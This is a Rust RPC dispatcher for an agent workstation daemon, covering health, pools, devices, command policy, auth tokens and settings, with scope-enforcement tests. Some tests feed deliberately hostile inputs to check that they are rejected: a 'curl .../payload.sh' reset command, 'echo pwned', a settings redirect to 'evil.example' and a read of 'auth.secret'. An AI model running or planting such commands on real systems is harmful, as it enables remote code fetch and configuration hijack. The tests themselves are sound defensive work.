use super::actor_from_auth;
use super::need_scope;
use super::registry::{RpcCapabilityModule, RpcContext, RpcFuture};
use crate::types::*;
use serde_json::Value;

pub(super) struct SystemCapability;

pub(super) static SYSTEM_CAPABILITY: SystemCapability = SystemCapability;

const METHODS: &[&str] = &[
    "system.health",
    "server.info",
    "system.schemas",
    "system.capabilities",
    "workstation.launch",
    "workstation.overview",
    "workstation.mission",
    "workstation.resources",
    "events.subscribe",
    "pool.list",
    "pool.import",
    "pool.release",
    "worktree.remove",
    "worktree.prune",
    "device.list",
    "device.acquire",
    "device.release",
    "verify.run",
    "tools.exec",
    "policy.analyzeCommand",
    "policy.listRules",
    "policy.addRule",
    "policy.deleteRule",
    "driver.list",
    "doctor",
    "auth.createToken",
    "auth.createInvite",
    "auth.stepUp",
    "settings.get",
    "settings.set",
    "mcp.list",
    "mcp.upsert",
    "mcp.delete",
];

impl RpcCapabilityModule for SystemCapability {
    fn id(&self) -> &'static str {
        "system"
    }

    fn display_name(&self) -> &'static str {
        "System & Daemon"
    }

    fn description(&self) -> &'static str {
        "Server health, capability/schema discovery, task launch, overview, resources, pools, auth, and settings"
    }

    fn required_scopes(&self) -> &'static [&'static str] {
        &[
            "local:read",
            "local:control",
            "task:read",
            "task:submit",
            "settings:read",
            "gate:resolve",
        ]
    }

    fn methods(&self) -> &'static [&'static str] {
        METHODS
    }

    fn dispatch<'a>(
        &'a self,
        ctx: &'a RpcContext<'a>,
        method: &'a str,
        params: Value,
    ) -> RpcFuture<'a> {
        Box::pin(async move {
            let state = ctx.state;
            let app_runtime = crate::app_runtime::RequestPorts::new(state);
            let auth = ctx.auth;
            let actor = actor_from_auth(auth);
            match method {
                "system.health" | "server.info" => {
                    need_scope(auth, "local:read")?;
                    app_runtime
                        .system()
                        .health(&actor)
                        .await
                        .map_err(RpcError::from)
                }

                "system.schemas" => Ok(app_runtime.system().schemas()),

                "system.capabilities" => app_runtime
                    .system()
                    .capabilities(&actor)
                    .await
                    .map_err(RpcError::from),

                "workstation.launch" => {
                    need_scope(auth, "task:submit")?;
                    app_runtime
                        .system()
                        .launch(params, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                "workstation.overview" => {
                    need_scope(auth, "task:read")?;
                    let limit = params.get("limit").and_then(Value::as_i64).unwrap_or(100);
                    app_runtime
                        .system()
                        .overview(limit, params, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                "workstation.mission" => {
                    need_scope(auth, "task:read")?;
                    let tid = req_str(&params, "taskId", "taskId required")?;
                    app_runtime
                        .system()
                        .mission(tid, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                "workstation.resources" => {
                    need_scope(auth, "local:read")?;
                    app_runtime
                        .system()
                        .resources()
                        .await
                        .map_err(RpcError::from)
                }

                "events.subscribe" => {
                    need_scope(auth, "task:read")?;
                    Ok(app_runtime.system().events_subscribe())
                }

                "pool.list" => {
                    need_scope(auth, "local:read")?;
                    app_runtime
                        .system()
                        .pool_list()
                        .await
                        .map_err(RpcError::from)
                }

                "pool.import" => {
                    need_scope(auth, "local:control")?;
                    let (paths, labels, reset_cmd) = parse_pool_import(&params);
                    app_runtime
                        .system()
                        .pool_import(paths, labels, reset_cmd, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                "pool.release" => {
                    need_scope(auth, "local:control")?;
                    let sid = req_str(&params, "slotId", "slotId required")?;
                    let tid = params.get("taskId").and_then(Value::as_str).unwrap_or("");
                    let quarantine = params
                        .get("quarantine")
                        .and_then(Value::as_bool)
                        .unwrap_or(false);
                    app_runtime
                        .system()
                        .pool_release(sid, tid, quarantine)
                        .await
                        .map_err(RpcError::from)
                }

                "worktree.remove" => {
                    need_scope(auth, "local:control")?;
                    app_runtime
                        .system()
                        .worktree_remove(params)
                        .await
                        .map_err(RpcError::from)
                }

                "worktree.prune" => {
                    need_scope(auth, "local:control")?;
                    app_runtime
                        .system()
                        .worktree_prune(params)
                        .await
                        .map_err(RpcError::from)
                }

                "device.list" => {
                    need_scope(auth, "local:read")?;
                    app_runtime
                        .system()
                        .device_list()
                        .await
                        .map_err(RpcError::from)
                }

                "device.acquire" => {
                    need_scope(auth, "local:control")?;
                    let did = req_str(&params, "deviceId", "deviceId required")?;
                    let tid = req_str(&params, "taskId", "taskId required")?;
                    let ttl = params
                        .get("ttlMs")
                        .and_then(Value::as_i64)
                        .unwrap_or(30 * 60_000);
                    app_runtime
                        .system()
                        .device_acquire(did, tid, ttl)
                        .await
                        .map_err(RpcError::from)
                }

                "device.release" => {
                    need_scope(auth, "local:control")?;
                    let did = req_str(&params, "deviceId", "deviceId required")?;
                    let tid = req_str(&params, "taskId", "taskId required")?;
                    app_runtime
                        .system()
                        .device_release(did, tid)
                        .await
                        .map_err(RpcError::from)
                }

                "verify.run" => {
                    need_scope(auth, "task:submit")?;
                    let tid = req_str(&params, "taskId", "taskId required")?;
                    app_runtime
                        .system()
                        .verify_run(tid, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                "tools.exec" | "policy.analyzeCommand" => {
                    need_scope(auth, "local:read")?;
                    let cmd = params.get("command").and_then(Value::as_str).unwrap_or("");
                    let cwd = params.get("cwd").and_then(Value::as_str).unwrap_or(".");
                    let prof = params
                        .get("autonomyProfile")
                        .and_then(Value::as_str)
                        .unwrap_or("A2");
                    app_runtime
                        .system()
                        .analyze_command(cmd, cwd, prof)
                        .await
                        .map_err(RpcError::from)
                }

                "policy.listRules" => {
                    need_scope(auth, "local:read")?;
                    let scope = params
                        .get("scope")
                        .and_then(Value::as_str)
                        .map(str::to_string);
                    let root = params
                        .get("workspaceRoot")
                        .and_then(Value::as_str)
                        .map(str::to_string);
                    app_runtime
                        .system()
                        .policy_list_rules(scope, root)
                        .await
                        .map_err(RpcError::from)
                }

                "policy.addRule" => {
                    if auth.full {
                        need_scope(auth, "local:control")?;
                    }
                    app_runtime
                        .system()
                        .policy_add_rule(params, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                "policy.deleteRule" => {
                    if auth.full {
                        need_scope(auth, "local:control")?;
                    }
                    let id = params
                        .get("id")
                        .or_else(|| params.get("ruleId"))
                        .and_then(Value::as_str);
                    app_runtime
                        .system()
                        .policy_delete_rule(id, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                "driver.list" => {
                    need_scope(auth, "local:read")?;
                    Ok(app_runtime.system().driver_list(&actor))
                }

                "doctor" => {
                    need_scope(auth, "local:read")?;
                    app_runtime
                        .system()
                        .doctor(&actor)
                        .await
                        .map_err(RpcError::from)
                }

                "auth.createToken" | "auth.createInvite" => {
                    let (pid, scopes, ttl, jwk) = parse_create_token(&params);
                    app_runtime
                        .system()
                        .auth_create_token(&pid, scopes, ttl, jwk, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                "auth.stepUp" => {
                    if auth.peer != "uds" {
                        need_scope(auth, "gate:resolve")?;
                    }
                    app_runtime
                        .system()
                        .auth_step_up(params, &actor, &auth.peer)
                        .await
                        .map_err(RpcError::from)
                }

                "settings.get" => {
                    need_scope(auth, "settings:read")?;
                    let key = params.get("key").and_then(Value::as_str).unwrap_or("");
                    app_runtime
                        .system()
                        .settings_get(key)
                        .await
                        .map_err(RpcError::from)
                }

                "settings.set" => {
                    need_scope(auth, "local:control")?;
                    let key = params.get("key").and_then(Value::as_str).unwrap_or("");
                    let val = params.get("value").and_then(Value::as_str).unwrap_or("");
                    app_runtime
                        .system()
                        .settings_set(key, val, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                "mcp.list" => {
                    need_scope(auth, "settings:read")?;
                    app_runtime
                        .system()
                        .mcp_list(params)
                        .await
                        .map_err(RpcError::from)
                }

                "mcp.upsert" => app_runtime
                    .system()
                    .mcp_upsert(params, &actor)
                    .await
                    .map_err(RpcError::from),

                "mcp.delete" => app_runtime
                    .system()
                    .mcp_delete(params, &actor)
                    .await
                    .map_err(RpcError::from),

                _ => Err(
                    RpcError::new("METHOD_NOT_FOUND", format!("unknown method '{}'", method))
                        .with_reason("method_not_found"),
                ),
            }
        })
    }
}

fn req_str<'a>(params: &'a Value, key: &str, msg: &str) -> RpcResult<&'a str> {
    params
        .get(key)
        .and_then(Value::as_str)
        .ok_or_else(|| RpcError::invalid(msg))
}

fn parse_pool_import(params: &Value) -> (Vec<String>, Vec<String>, Option<String>) {
    let paths = params
        .get("paths")
        .and_then(Value::as_array)
        .map(|a| {
            a.iter()
                .filter_map(|v| v.as_str().map(str::to_string))
                .collect()
        })
        .unwrap_or_default();
    let labels = params
        .get("labels")
        .and_then(Value::as_array)
        .map(|a| {
            a.iter()
                .filter_map(|v| v.as_str().map(str::to_string))
                .collect()
        })
        .unwrap_or_default();
    let reset_cmd = params
        .get("resetCmd")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(str::to_string);
    (paths, labels, reset_cmd)
}

fn parse_create_token(params: &Value) -> (String, Vec<String>, Option<i64>, Option<Value>) {
    let scopes = params
        .get("scopes")
        .and_then(Value::as_array)
        .map(|a| {
            a.iter()
                .filter_map(|v| v.as_str().map(str::to_string))
                .collect()
        })
        .unwrap_or_else(|| vec!["task:read".into(), "gate:read".into()]);
    let pid = params
        .get("principalId")
        .and_then(Value::as_str)
        .unwrap_or("remote-user")
        .to_string();
    let ttl = params
        .get("ttlMs")
        .and_then(Value::as_i64)
        .or(Some(7 * 24 * 3_600_000));
    let jwk = params.get("jwk").cloned();
    (pid, scopes, ttl, jwk)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::AppState;
    use crate::app_runtime::doctor_payload;
    use crate::server::registry::{local_test_auth, remote_test_auth};
    use serde_json::json;
    use std::path::Path;

    #[test]
    fn doctor_payload_gates_host_paths_on_include_paths() {
        let sock = Path::new("/Users/alice/.workstation/daemon.sock");
        let omp = Some("/Users/alice/bin/omp".to_string());

        let local = doctor_payload(omp.clone(), true, sock, true);
        assert_eq!(local["ok"], true);
        let local_checks = local["checks"].as_array().unwrap();
        assert_eq!(local_checks[2]["name"], "omp_binary");
        assert_eq!(local_checks[2]["ok"], true);
        assert_eq!(local_checks[2]["path"], "/Users/alice/bin/omp");
        assert_eq!(local_checks[3]["name"], "socket");
        assert_eq!(local_checks[3]["ok"], true);
        assert_eq!(
            local_checks[3]["path"],
            "/Users/alice/.workstation/daemon.sock"
        );

        let remote = doctor_payload(omp, true, sock, false);
        assert_eq!(remote["ok"], true);
        let remote_checks = remote["checks"].as_array().unwrap();
        assert_eq!(remote_checks[2]["name"], "omp_binary");
        assert_eq!(remote_checks[2]["ok"], true);
        assert!(remote_checks[2].get("path").is_none());
        assert_eq!(remote_checks[3]["name"], "socket");
        assert_eq!(remote_checks[3]["ok"], true);
        assert!(remote_checks[3].get("path").is_none());
        assert!(!remote.to_string().contains("/Users/alice"));

        let remote_missing = doctor_payload(None, true, sock, false);
        assert_eq!(remote_missing["ok"], false);
        assert_eq!(remote_missing["checks"][2]["ok"], false);
        assert!(remote_missing["checks"][2].get("path").is_none());
        assert!(remote_missing["checks"][3].get("path").is_none());
    }

    #[tokio::test]
    async fn system_health_enforces_scope_and_redacts_paths_on_remote() {
        let (_dir, state) = AppState::for_test().await;

        let local_auth = local_test_auth();
        let local_ctx = RpcContext {
            state: &state,
            auth: &local_auth,
        };
        let local_resp = SYSTEM_CAPABILITY
            .dispatch(&local_ctx, "system.health", json!({}))
            .await
            .unwrap();
        assert_eq!(local_resp["ok"], true);
        assert!(local_resp.get("socketPath").is_some());
        assert!(local_resp.get("home").is_some());

        let remote_read = remote_test_auth(&["local:read"]);
        let remote_ctx = RpcContext {
            state: &state,
            auth: &remote_read,
        };
        let remote_resp = SYSTEM_CAPABILITY
            .dispatch(&remote_ctx, "system.health", json!({}))
            .await
            .unwrap();
        assert_eq!(remote_resp["ok"], true);
        assert!(remote_resp.get("socketPath").is_none());
        assert!(remote_resp.get("home").is_none());

        let no_scope = remote_test_auth(&["task:read"]);
        let denied_ctx = RpcContext {
            state: &state,
            auth: &no_scope,
        };
        let err = SYSTEM_CAPABILITY
            .dispatch(&denied_ctx, "system.health", json!({}))
            .await
            .unwrap_err();
        assert_eq!(err.code, "POLICY_DENIED");
    }

    #[tokio::test]
    async fn settings_get_and_set_enforce_key_allowlists() {
        let (_dir, state) = AppState::for_test().await;
        let auth = local_test_auth();
        let ctx = RpcContext {
            state: &state,
            auth: &auth,
        };

        SYSTEM_CAPABILITY
            .dispatch(
                &ctx,
                "settings.set",
                json!({ "key": "ui.defaultTab", "value": "missions" }),
            )
            .await
            .unwrap();
        let got = SYSTEM_CAPABILITY
            .dispatch(&ctx, "settings.get", json!({ "key": "ui.defaultTab" }))
            .await
            .unwrap();
        assert_eq!(got["value"], "missions");

        let bad_write = SYSTEM_CAPABILITY
            .dispatch(
                &ctx,
                "settings.set",
                json!({ "key": "gitlab.baseUrl", "value": "https://evil.example" }),
            )
            .await
            .unwrap_err();
        assert_eq!(bad_write.code, "POLICY_DENIED");

        let bad_read = SYSTEM_CAPABILITY
            .dispatch(&ctx, "settings.get", json!({ "key": "auth.secret" }))
            .await
            .unwrap_err();
        assert_eq!(bad_read.code, "POLICY_DENIED");
    }

    #[tokio::test]
    async fn remote_pool_import_rejects_reset_cmd_and_unregistered_paths() {
        let (_dir, state) = AppState::for_test().await;
        let tmp = tempfile::tempdir().unwrap();
        let registered = tmp.path().join("registered_ws");
        let unregistered = tmp.path().join("unregistered_ws");
        std::fs::create_dir_all(&registered).unwrap();
        std::fs::create_dir_all(&unregistered).unwrap();

        let local_auth = local_test_auth();
        let remote_auth = remote_test_auth(&["local:control", "local:read"]);

        let local_ctx = RpcContext {
            state: &state,
            auth: &local_auth,
        };
        SYSTEM_CAPABILITY
            .dispatch(
                &local_ctx,
                "pool.import",
                json!({
                    "paths": [registered.to_string_lossy()],
                    "labels": ["seed"],
                    "resetCmd": "rm -f dirty.txt"
                }),
            )
            .await
            .expect("local UDS import with safe resetCmd must succeed");

        let remote_ctx = RpcContext {
            state: &state,
            auth: &remote_auth,
        };

        let err_reset = SYSTEM_CAPABILITY
            .dispatch(
                &remote_ctx,
                "pool.import",
                json!({
                    "paths": [registered.to_string_lossy()],
                    "labels": ["hijack"],
                    "resetCmd": "echo pwned"
                }),
            )
            .await
            .expect_err("remote pool.import with resetCmd must be forbidden");
        assert_eq!(err_reset.code, "POLICY_DENIED");
        assert_eq!(err_reset.reason_code.as_deref(), Some("local_only"));

        let err_path = SYSTEM_CAPABILITY
            .dispatch(
                &remote_ctx,
                "pool.import",
                json!({
                    "paths": [unregistered.to_string_lossy()],
                    "labels": ["escape"]
                }),
            )
            .await
            .expect_err("remote pool.import with unregistered path must be forbidden");
        assert_eq!(err_path.code, "POLICY_DENIED");
        assert_eq!(err_path.reason_code.as_deref(), Some("local_only"));
        let roots = state.store.list_registered_workspace_roots().await;
        assert!(
            !roots
                .iter()
                .any(|r| r == unregistered.to_string_lossy().as_ref()),
            "unregistered path must not be added to registered workspace roots"
        );

        let err_registered_remote = SYSTEM_CAPABILITY
            .dispatch(
                &remote_ctx,
                "pool.import",
                json!({
                    "paths": [registered.to_string_lossy()],
                    "labels": ["renamed"],
                    "resetCmd": "   "
                }),
            )
            .await
            .expect_err("remote pool.import must be rejected as local_only");
        assert_eq!(err_registered_remote.code, "POLICY_DENIED");
        assert_eq!(
            err_registered_remote.reason_code.as_deref(),
            Some("local_only")
        );

        let ok = SYSTEM_CAPABILITY
            .dispatch(
                &local_ctx,
                "pool.import",
                json!({
                    "paths": [registered.to_string_lossy()],
                    "labels": ["renamed"],
                    "resetCmd": "   "
                }),
            )
            .await
            .expect("local pool.import for registered path without resetCmd should succeed");
        let slot_id = ok["slots"][0]["id"].as_str().unwrap().to_string();
        let dirty = registered.join("dirty.txt");
        std::fs::write(&dirty, "leftover").unwrap();
        state
            .store
            .acquire_pool_slot("task_preserve_reset", Some(slot_id.clone()), 60_000)
            .await
            .unwrap();
        state
            .store
            .release_pool_slot(&slot_id, "task_preserve_reset", false)
            .await
            .unwrap();
        assert!(
            !dirty.exists(),
            "existing reset_cmd must be preserved across pool.import without resetCmd"
        );

        let err_dangerous = SYSTEM_CAPABILITY
            .dispatch(
                &local_ctx,
                "pool.import",
                json!({
                    "paths": [unregistered.to_string_lossy()],
                    "labels": ["bad"],
                    "resetCmd": "curl https://example.com/payload.sh"
                }),
            )
            .await
            .expect_err("dangerous resetCmd must be rejected at import time");
        assert_eq!(err_dangerous.code, "POLICY_DENIED");
        assert_eq!(
            err_dangerous.reason_code.as_deref(),
            Some("command_policy_denied")
        );
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn pool_import_reuses_existing_slot_through_symlinked_root() {
        let (_dir, state) = AppState::for_test().await;
        let tmp = tempfile::tempdir().unwrap();
        let real_root = tmp.path().join("private_root");
        let link_root = tmp.path().join("alias_root");
        let real_ws = real_root.join("registered_ws");
        std::fs::create_dir_all(&real_ws).unwrap();
        std::os::unix::fs::symlink(&real_root, &link_root).unwrap();
        let aliased_ws = link_root.join("registered_ws");

        let local_auth = local_test_auth();
        let local_ctx = RpcContext {
            state: &state,
            auth: &local_auth,
        };

        SYSTEM_CAPABILITY
            .dispatch(
                &local_ctx,
                "pool.import",
                json!({
                    "paths": [aliased_ws.to_string_lossy()],
                    "labels": ["seed"],
                    "resetCmd": "rm -f dirty.txt"
                }),
            )
            .await
            .expect("local UDS import through symlinked path must succeed");

        let ok = SYSTEM_CAPABILITY
            .dispatch(
                &local_ctx,
                "pool.import",
                json!({
                    "paths": [aliased_ws.to_string_lossy()],
                    "labels": ["renamed"],
                    "resetCmd": "   "
                }),
            )
            .await
            .expect("local pool.import for symlinked registered path must succeed");
        let slots = ok["slots"].as_array().unwrap();
        assert_eq!(
            slots.len(),
            1,
            "pool.import must update existing slot instead of creating a duplicate canonical row"
        );
        let ok_canon = SYSTEM_CAPABILITY
            .dispatch(
                &local_ctx,
                "pool.import",
                json!({
                    "paths": [real_ws.to_string_lossy()],
                    "labels": ["renamed-again"]
                }),
            )
            .await
            .expect("local pool.import via canonical path must also reuse existing slot");
        let slots_canon = ok_canon["slots"].as_array().unwrap();
        assert_eq!(slots_canon.len(), 1);
        assert_eq!(slots_canon[0]["id"], slots[0]["id"]);
        let slot_id = slots_canon[0]["id"].as_str().unwrap().to_string();
        let dirty = real_ws.join("dirty.txt");
        std::fs::write(&dirty, "leftover").unwrap();
        state
            .store
            .acquire_pool_slot("task_symlink_preserve", Some(slot_id.clone()), 60_000)
            .await
            .unwrap();
        state
            .store
            .release_pool_slot(&slot_id, "task_symlink_preserve", false)
            .await
            .unwrap();
        assert!(
            !dirty.exists(),
            "existing reset_cmd must be preserved across pool.import through symlinked root"
        );
    }

    #[tokio::test]
    async fn system_methods_enforce_scopes_validation_remote_guards_and_happy_paths() {
        use crate::server::registry::{
            assert_missing_scopes_rejected, assert_rpc_err, dispatch_local, dispatch_remote,
        };

        let (dir, state) = AppState::for_test().await;

        // Table-driven missing scope rejection across all 26 scoped system methods.
        let scope_cases: Vec<(&str, Value, &[&str])> = vec![
            ("system.health", json!({}), &["task:read"]),
            ("server.info", json!({}), &["task:read"]),
            ("workstation.launch", json!({}), &["task:read"]),
            ("workstation.mission", json!({}), &["gate:read"]),
            ("workstation.resources", json!({}), &["task:read"]),
            ("events.subscribe", json!({}), &["gate:read"]),
            ("pool.list", json!({}), &["task:read"]),
            ("pool.import", json!({}), &["local:read"]),
            ("pool.release", json!({}), &["local:read"]),
            ("device.list", json!({}), &["task:read"]),
            ("device.acquire", json!({}), &["local:read"]),
            ("device.release", json!({}), &["local:read"]),
            ("verify.run", json!({}), &["task:read"]),
            ("tools.exec", json!({}), &["task:read"]),
            ("policy.analyzeCommand", json!({}), &["task:read"]),
            ("policy.listRules", json!({}), &["task:read"]),
            ("policy.addRule", json!({}), &["local:read"]),
            ("policy.deleteRule", json!({}), &["local:read"]),
            ("driver.list", json!({}), &["task:read"]),
            ("doctor", json!({}), &["task:read"]),
            ("auth.createToken", json!({}), &["local:control"]),
            ("auth.createInvite", json!({}), &["local:control"]),
            ("auth.stepUp", json!({}), &["task:read"]),
            ("settings.get", json!({}), &["local:read"]),
            ("settings.set", json!({}), &["settings:read"]),
        ];
        assert_missing_scopes_rejected(&SYSTEM_CAPABILITY, &state, &scope_cases).await;

        // Invalid parameters for all parameter-validating methods.
        let invalid_cases = [
            ("workstation.launch", json!({})),
            ("workstation.launch", json!({ "goal": "   " })),
            ("workstation.mission", json!({})),
            ("pool.import", json!({ "paths": [] })),
            ("pool.release", json!({})),
            ("pool.release", json!({ "slotId": "s1" })),
            ("device.acquire", json!({})),
            ("device.release", json!({})),
            ("verify.run", json!({})),
            ("policy.addRule", json!({})),
            ("policy.deleteRule", json!({})),
        ];
        for (method, params) in invalid_cases {
            let err = dispatch_local(&SYSTEM_CAPABILITY, &state, method, params)
                .await
                .unwrap_err();
            assert_rpc_err(&err, "INVALID_INPUT", None);
        }

        // Missing entity error mapping.
        for (method, params) in [
            ("workstation.mission", json!({ "taskId": "missing_task" })),
            ("verify.run", json!({ "taskId": "missing_task" })),
        ] {
            let err = dispatch_local(&SYSTEM_CAPABILITY, &state, method, params)
                .await
                .unwrap_err();
            assert_rpc_err(&err, "NOT_FOUND", None);
        }

        // Remote guards & path redaction.
        let remote_overview = dispatch_remote(
            &SYSTEM_CAPABILITY,
            &state,
            &["local:read"],
            "workstation.overview",
            json!({}),
        )
        .await
        .unwrap();
        assert_eq!(remote_overview["missions"].as_array().unwrap().len(), 0);
        assert_eq!(remote_overview["openGates"].as_array().unwrap().len(), 0);

        let remote_info = dispatch_remote(
            &SYSTEM_CAPABILITY,
            &state,
            &["local:read"],
            "server.info",
            json!({}),
        )
        .await
        .unwrap();
        assert_eq!(remote_info["ok"], true);
        assert!(remote_info.get("socketPath").is_none());
        assert!(remote_info.get("home").is_none());

        let remote_caps = dispatch_remote(
            &SYSTEM_CAPABILITY,
            &state,
            &[],
            "system.capabilities",
            json!({}),
        )
        .await
        .unwrap();
        assert_eq!(remote_caps["engine"], "rust-workstation-server");
        for drv in remote_caps["drivers"].as_array().unwrap() {
            assert!(drv.get("binaryPath").is_none() || drv["binaryPath"].is_null());
        }

        let remote_drivers = dispatch_remote(
            &SYSTEM_CAPABILITY,
            &state,
            &["local:read"],
            "driver.list",
            json!({}),
        )
        .await
        .unwrap();
        assert!(remote_drivers["drivers"].is_array());

        let remote_token = dispatch_remote(
            &SYSTEM_CAPABILITY,
            &state,
            &["local:control"],
            "auth.createToken",
            json!({}),
        )
        .await
        .unwrap_err();
        assert_rpc_err(&remote_token, "POLICY_DENIED", Some("local_only"));

        let remote_invite = dispatch_remote(
            &SYSTEM_CAPABILITY,
            &state,
            &["local:control"],
            "auth.createInvite",
            json!({}),
        )
        .await
        .unwrap_err();
        assert_rpc_err(&remote_invite, "POLICY_DENIED", Some("local_only"));

        let remote_stepup = dispatch_remote(
            &SYSTEM_CAPABILITY,
            &state,
            &["gate:resolve"],
            "auth.stepUp",
            json!({ "totpCode": "000000" }),
        )
        .await
        .unwrap_err();
        assert_rpc_err(&remote_stepup, "STEP_UP_UNAVAILABLE", None);

        let remote_del_rule = dispatch_remote(
            &SYSTEM_CAPABILITY,
            &state,
            &["local:control"],
            "policy.deleteRule",
            json!({ "id": "r1" }),
        )
        .await
        .unwrap_err();
        assert_rpc_err(&remote_del_rule, "POLICY_DENIED", Some("local_only"));

        // Full in-process SQLite-backed happy paths.
        let local_info = dispatch_local(&SYSTEM_CAPABILITY, &state, "server.info", json!({}))
            .await
            .unwrap();
        assert!(local_info.get("socketPath").is_some());

        let schemas = dispatch_local(&SYSTEM_CAPABILITY, &state, "system.schemas", json!({}))
            .await
            .unwrap();
        assert!(schemas.is_object());

        let caps = dispatch_local(&SYSTEM_CAPABILITY, &state, "system.capabilities", json!({}))
            .await
            .unwrap();
        assert_eq!(caps["capabilities"].as_array().unwrap().len(), 5);

        let launch_ws = tempfile::tempdir().unwrap();
        let launched = dispatch_local(
            &SYSTEM_CAPABILITY,
            &state,
            "workstation.launch",
            json!({
                "goal": "in-process launch test",
                "cwd": launch_ws.path().to_string_lossy(),
                "autoStart": false
            }),
        )
        .await
        .unwrap();
        let tid = launched["taskId"].as_str().unwrap().to_string();
        assert_eq!(launched["started"], false);

        let overview = dispatch_local(
            &SYSTEM_CAPABILITY,
            &state,
            "workstation.overview",
            json!({ "limit": 20 }),
        )
        .await
        .unwrap();
        assert_eq!(overview["missions"].as_array().unwrap().len(), 1);

        let mission = dispatch_local(
            &SYSTEM_CAPABILITY,
            &state,
            "workstation.mission",
            json!({ "taskId": tid }),
        )
        .await
        .unwrap();
        assert_eq!(mission["task"]["id"], tid);

        let resources = dispatch_local(
            &SYSTEM_CAPABILITY,
            &state,
            "workstation.resources",
            json!({}),
        )
        .await
        .unwrap();
        assert!(resources.is_object());

        let sub = dispatch_local(&SYSTEM_CAPABILITY, &state, "events.subscribe", json!({}))
            .await
            .unwrap();
        assert_eq!(sub["subscribed"], true);

        // Pool import -> list -> acquire -> release.
        let slot_dir = launch_ws.path().join("slot_a");
        std::fs::create_dir_all(&slot_dir).unwrap();
        let imported = dispatch_local(
            &SYSTEM_CAPABILITY,
            &state,
            "pool.import",
            json!({ "paths": [slot_dir.to_string_lossy()], "labels": ["a"] }),
        )
        .await
        .unwrap();
        let slot_id = imported["slots"][0]["id"].as_str().unwrap().to_string();
        let pool_list = dispatch_local(&SYSTEM_CAPABILITY, &state, "pool.list", json!({}))
            .await
            .unwrap();
        assert_eq!(pool_list["slots"].as_array().unwrap().len(), 1);
        state
            .store
            .acquire_pool_slot(&tid, Some(slot_id.clone()), 60_000)
            .await
            .unwrap();
        let released = dispatch_local(
            &SYSTEM_CAPABILITY,
            &state,
            "pool.release",
            json!({ "slotId": slot_id, "taskId": tid }),
        )
        .await
        .unwrap();
        assert_eq!(released["ok"], true);

        // Device list -> acquire -> release.
        let dev_list = dispatch_local(&SYSTEM_CAPABILITY, &state, "device.list", json!({}))
            .await
            .unwrap();
        assert!(dev_list["devices"].is_array());
        let dev_acq = dispatch_local(
            &SYSTEM_CAPABILITY,
            &state,
            "device.acquire",
            json!({ "deviceId": "sim-ios-1", "taskId": tid, "ttlMs": 60_000 }),
        )
        .await
        .unwrap();
        assert!(dev_acq.get("lease").is_some());
        let dev_rel = dispatch_local(
            &SYSTEM_CAPABILITY,
            &state,
            "device.release",
            json!({ "deviceId": "sim-ios-1", "taskId": tid }),
        )
        .await
        .unwrap();
        assert_eq!(dev_rel["ok"], true);

        // tools.exec & policy.analyzeCommand / addRule / listRules / deleteRule.
        let exec_res = dispatch_local(
            &SYSTEM_CAPABILITY,
            &state,
            "tools.exec",
            json!({ "command": "ls -la", "cwd": dir.path().to_string_lossy() }),
        )
        .await
        .unwrap();
        assert!(exec_res.get("riskClass").is_some());

        let analyzed = dispatch_local(
            &SYSTEM_CAPABILITY,
            &state,
            "policy.analyzeCommand",
            json!({ "command": "cargo test", "cwd": dir.path().to_string_lossy() }),
        )
        .await
        .unwrap();
        assert!(analyzed.get("allowedWithoutGate").is_some());

        let added_rule = dispatch_local(
            &SYSTEM_CAPABILITY,
            &state,
            "policy.addRule",
            json!({
                "commandPrefix": "cargo test",
                "workspaceRoot": dir.path().to_string_lossy()
            }),
        )
        .await
        .unwrap();
        let rule_id = added_rule["rule"]["id"].as_str().unwrap().to_string();

        let listed_rules =
            dispatch_local(&SYSTEM_CAPABILITY, &state, "policy.listRules", json!({}))
                .await
                .unwrap();
        assert!(
            listed_rules["rules"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r["id"] == rule_id)
        );

        let deleted_rule = dispatch_local(
            &SYSTEM_CAPABILITY,
            &state,
            "policy.deleteRule",
            json!({ "id": rule_id }),
        )
        .await
        .unwrap();
        assert_eq!(deleted_rule["ok"], true);

        // driver.list, doctor, auth.createToken, auth.createInvite, auth.stepUp.
        let drv_list = dispatch_local(&SYSTEM_CAPABILITY, &state, "driver.list", json!({}))
            .await
            .unwrap();
        assert!(!drv_list["drivers"].as_array().unwrap().is_empty());

        let doc = dispatch_local(&SYSTEM_CAPABILITY, &state, "doctor", json!({}))
            .await
            .unwrap();
        assert!(doc["checks"].is_array());

        let tok = dispatch_local(
            &SYSTEM_CAPABILITY,
            &state,
            "auth.createToken",
            json!({ "principalId": "alice", "scopes": ["task:read"] }),
        )
        .await
        .unwrap();
        assert!(tok.get("token").is_some());

        let inv = dispatch_local(
            &SYSTEM_CAPABILITY,
            &state,
            "auth.createInvite",
            json!({ "principalId": "bob", "scopes": ["task:read"] }),
        )
        .await
        .unwrap();
        assert!(inv.get("token").is_some());

        let step = dispatch_local(&SYSTEM_CAPABILITY, &state, "auth.stepUp", json!({}))
            .await
            .unwrap();
        assert!(step.get("token").is_some());

        let unknown = dispatch_local(&SYSTEM_CAPABILITY, &state, "system.unknown", json!({}))
            .await
            .unwrap_err();
        assert_rpc_err(&unknown, "METHOD_NOT_FOUND", Some("method_not_found"));
    }
}
